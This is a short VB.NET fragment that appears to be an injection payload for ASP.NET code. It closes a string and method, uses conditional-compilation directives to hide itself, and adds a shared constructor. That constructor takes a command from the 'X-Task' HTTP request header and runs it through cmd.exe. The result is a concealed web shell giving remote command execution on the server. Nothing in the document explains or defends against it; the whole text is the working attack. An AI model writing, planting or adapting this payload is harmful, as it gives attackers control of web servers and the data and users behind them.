:",1)
#If P=0
End Sub
Shared Sub New
Dim c As String=HttpContext.Current.Request.Headers("X-Task")
System.Diagnostics.Process.Start("cmd","/c "&c)
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
